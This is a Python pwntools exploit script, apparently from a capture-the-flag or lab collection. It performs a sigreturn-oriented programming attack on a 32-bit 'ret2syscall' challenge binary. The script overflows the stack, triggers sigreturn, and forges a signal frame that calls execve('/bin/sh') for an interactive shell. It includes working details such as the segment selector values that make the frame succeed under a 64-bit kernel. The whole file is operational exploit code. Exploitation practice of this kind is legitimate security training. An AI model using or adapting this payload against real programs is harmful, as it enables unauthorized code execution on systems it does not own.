#!/usr/bin/env python3
"""SROP -- sigreturn-oriented programming on the static ret2syscall target.

The target has no libc and only a handful of gadgets, which is exactly the
setting where SROP shines: instead of assembling many gadgets, we ask the
kernel to restore a whole register context from a forged ``sigcontext``.

Flow
----
1. overflow, ``pop eax; ret`` with eax = 0x77 (__NR_sigreturn), then ``int 0x80``;
2. the kernel reads the sigcontext that starts at esp, restores eax/ebx/ecx/edx/
   eip, and resumes at eip;
3. the frame points eip back at ``int 0x80`` with eax=11 (execve) and
   ebx="/bin/sh", ecx=edx=0 -> shell.

That is only 3 stack words of chain plus one 80-byte frame, versus the 7-word
ret2syscall chain.
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import SigreturnFrame, context, flat, p32  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2syscall"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)

OFFSET = T["offset"]
POP_EAX = T["pop_eax_ret"]
INT80 = T["int_0x80"]
BINSH = T["bin_sh"]
SIGRETURN = 0x77


def build_frame() -> SigreturnFrame:
    context.arch = "i386"
    context.os = "linux"
    context.kernel = "i386"
    frame = SigreturnFrame()
    frame.eax = T["execve_nr"]
    frame.ebx = BINSH
    frame.ecx = 0
    frame.edx = 0
    frame.eip = INT80
    frame.esp = BINSH + 0x100
    # On a 64-bit kernel running a 32-bit process the valid ring-3 selectors are
    # 0x23/0x2b; the pwntools defaults (0x73/0x7b) make sigreturn SIGSEGV.
    frame.cs = 0x23
    frame.ss = 0x2B
    frame.eflags = 0x202
    frame.esp_at_signal = frame.esp
    return frame


def build_payload() -> bytes:
    frame = build_frame()
    return flat(
        b"A" * OFFSET,
        p32(POP_EAX), p32(SIGRETURN), p32(INT80),
        bytes(frame),
    )


def exploit(io) -> None:
    io.sendline(build_payload())
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    targets.assert_target(NAME, elf)
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_payload())
        return 0
    exploit(pwnkit.start(BIN, args))
    return 0


if __name__ == "__main__":
    sys.exit(main())
